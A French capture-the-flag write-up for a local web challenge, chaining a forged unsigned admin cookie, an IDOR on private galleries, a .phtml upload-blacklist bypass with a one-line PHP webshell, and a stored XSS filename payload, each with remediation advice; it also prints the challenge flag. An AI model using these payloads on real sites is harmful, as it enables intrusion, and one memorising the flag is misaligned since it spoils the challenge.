# Writeup — forge-gallery (challenge6)

Difficulté : Facile • Topics : Session Management → IDOR → RCE (upload)
URL : http://localhost:8006 • Flag : `UNIALONE{upload_phtml_rce_f0rg3_55e2}`

## Vue d'ensemble

Chaîne : **cookie d'identité/rôle non signé** (forge admin) → **IDOR sur les
galeries privées** (récupération du pense-bête de l'équipe design) →
**contournement de la blacklist d'upload** (`.phtml` oublié) → **webshell** →
flag dans l'environnement.

---

## Étape 1 — Session Management : cookie d'identité forgé

Connexion guest :

```bash
curl -s -c jar -X POST http://localhost:8006/index.php \
  -d "u=guest&p=guest2026" -i | grep -i set-cookie
# set-cookie: fg_auth=Z3Vlc3R8dXNlcg==; path=/
```

Le cookie est un simple base64 `user|role` **sans signature** :

```bash
echo 'Z3Vlc3R8dXNlcg==' | base64 -d   # guest|user
echo -n 'admin|admin' | base64        # YWRtaW58YWRtaW4=
```

Forge du rôle admin :

```bash
curl -s -H "Cookie: fg_auth=YWRtaW58YWRtaW4=" http://localhost:8006/admin.php -o /dev/null -w "%{http_code}\n"
# 200 — le panel d'upload est accessible
```

**Pourquoi ça marche** : le serveur fait confiance à des données modifiables
par le client. **Remédiation** : sessions côté serveur ou cookies signés
(HMAC/itsdangerous) ; rôle jamais transporté en clair.

## Étape 2 — IDOR : galeries privées d'un autre utilisateur

`gallery.php` accepte `?owner=` et `?visibility=` **sans aucun contrôle de
propriété** :

```bash
curl -s -H "Cookie: fg_auth=YWRtaW58YWRtaW4=" \
  "http://localhost:8006/gallery.php?owner=admin&visibility=private" | grep -i "pense"
```

```
Pense-bete (equipe design) : le filtre d'upload blacklist php, php3, php4, php5,
pht, phar, phps — .phtml n'est PAS filtre (TODO urgent, cf. ticket FG-58)
```

(Le même appel fonctionne avec le cookie guest : l'IDOR est indépendant du
contournement d'étape 1 — deux failles distinctes.)

**Pourquoi ça marche** : autorisation au niveau objet absente.
**Remédiation** : `WHERE owner = current_user` sauf rôle administrateur vérifié
côté serveur.

## Étape 3 — RCE : contournement de la blacklist d'upload

Le filtre est une **blacklist** : `.php`, `.php3/4/5`, `.pht`, `.phar`, `.phps`
— mais pas `.phtml`, exécuté par Apache (config legacy). Création d'un shell :

```bash
cat > shell.phtml <<'EOF'
<?php system($_GET['c']); ?>
EOF
curl -s -H "Cookie: fg_auth=YWRtaW58YWRtaW4=" \
  -F "f=@shell.phtml" -F "vis=private" http://localhost:8006/admin.php | grep -o "publie.*"
```

Exécution :

```bash
curl -s "http://localhost:8006/uploads/shell.phtml?c=env" | grep Unialone
```

```
UNIALONE{upload_phtml_rce_f0rg3_55e2}
```

**Pourquoi ça marche** : blacklist au lieu d'allow-list + dossier d'upload
exécutable. **Remédiation** : allow-list stricte (png/jpg/webp), renommage
serveur, vérification du contenu (magic bytes), dossier d'uploads NON exécutable
(`SetHandler default`), isolation (conteneur sans droits d'écriture sur le code).

## Bonus pédagogique — XSS stockée via nom de fichier

Le nom de fichier est rendu **sans échappement** dans `gallery.php`. Un fichier
nommé `<img src=x onerror=alert(1)>.png` injecte du HTML persistant pour tout
visiteur de la galerie (stocké en base).

**Remédiation** : `htmlspecialchars` à l'affichage, CSP, nommage serveur des
fichiers.

## Flag

```
UNIALONE{upload_phtml_rce_f0rg3_55e2}
```

Emplacement : variable d'environnement `FLAG` du conteneur `web`, également
dans `flag.txt` à la racine du challenge.

## Récapitulatif remédiation

| Vuln | Cause racine | Fix |
|---|---|---|
| Cookie forgeable | identité client non signée | sessions serveur / cookies signés |
| IDOR | pas de contrôle de propriété | owner check côté serveur |
| RCE upload | blacklist + dossier exécutable | allow-list + dossier non exécutable |
| XSS stockée | sortie non échappée | échappement + CSP |
